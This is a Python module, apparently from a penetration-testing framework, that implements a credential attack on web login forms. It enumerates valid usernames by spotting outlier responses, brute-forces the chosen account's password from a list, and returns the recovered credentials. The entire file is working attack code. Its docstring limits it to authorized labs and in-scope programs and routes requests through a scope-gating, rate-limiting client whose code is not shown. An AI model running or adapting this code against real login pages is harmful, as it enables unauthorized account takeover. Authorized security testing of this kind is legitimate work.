"""Credential-attack capability — username enumeration via response differences
and password brute-force. Scope-gated + rate-limited via SafeClient.

Added to handle the authentication (non-OAuth) class of bugs. Enumeration works
by diffing responses: the username whose (status, length, error-text) differs
from the crowd is valid; then its password is brute-forced from a list.

Authorized targets only (labs / in-scope programs). No evasion; respects pacing.
"""
from __future__ import annotations

import re
from collections import Counter
from dataclasses import dataclass, field

from core.config import RunContext
from core.http import SafeClient

_ERR_MARKERS = ("invalid username", "incorrect password", "invalid password",
                "username or password", "login failed")


@dataclass
class EnumResult:
    valid_usernames: list[str] = field(default_factory=list)
    table: list[dict] = field(default_factory=list)


@dataclass
class AttackResult:
    valid_username: str | None = None
    valid_password: str | None = None
    enum: EnumResult | None = None
    note: str = ""


class LoginAttacker:
    def __init__(self, ctx: RunContext, login_url: str,
                 username_field: str = "username", password_field: str = "password"):
        self.ctx = ctx
        self.login_url = login_url
        self.uf = username_field
        self.pf = password_field
        self.client = SafeClient(ctx)

    def close(self):
        self.client.close()

    def _post(self, username: str, password: str):
        data = {self.uf: username, self.pf: password}
        return self.client.post(self.login_url, data=data, reason="login attempt")

    @staticmethod
    def _error_text(body: str) -> str:
        low = (body or "").lower()
        for m in _ERR_MARKERS:
            if m in low:
                return m
        return ""

    def enumerate_usernames(self, usernames: list[str],
                            probe_password: str = "Invalid-Probe-Pw-918273") -> EnumResult:
        rows = []
        for u in usernames:
            r = self._post(u, probe_password)
            if r is None:
                continue
            rows.append({"username": u, "status": r.status_code,
                         "len": len(r.text), "err": self._error_text(r.text)})
        if not rows:
            return EnumResult()

        # The crowd shares one (status, len, err). Valid usernames are the outliers.
        signature = Counter((x["status"], x["len"], x["err"]) for x in rows)
        common_sig, _ = signature.most_common(1)[0]
        valid = [x["username"] for x in rows
                 if (x["status"], x["len"], x["err"]) != common_sig]
        return EnumResult(valid_usernames=valid, table=rows)

    def _is_success(self, resp) -> bool:
        if resp is None:
            return False
        if resp.status_code in (301, 302, 303, 307, 308):
            loc = resp.headers.get("location", "").lower()
            return "login" not in loc        # redirect away from /login = success
        if resp.status_code == 200 and not self._error_text(resp.text):
            return True
        return False

    def bruteforce_password(self, username: str, passwords: list[str]) -> str | None:
        for p in passwords:
            r = self._post(username, p)
            if self._is_success(r):
                return p
        return None

    def run(self, usernames: list[str], passwords: list[str]) -> AttackResult:
        enum = self.enumerate_usernames(usernames)
        if not enum.valid_usernames:
            return AttackResult(enum=enum, note="no username stood out — responses uniform")
        username = enum.valid_usernames[0]
        pw = self.bruteforce_password(username, passwords)
        return AttackResult(valid_username=username, valid_password=pw, enum=enum,
                            note="solved" if pw else "username found, password not in list")
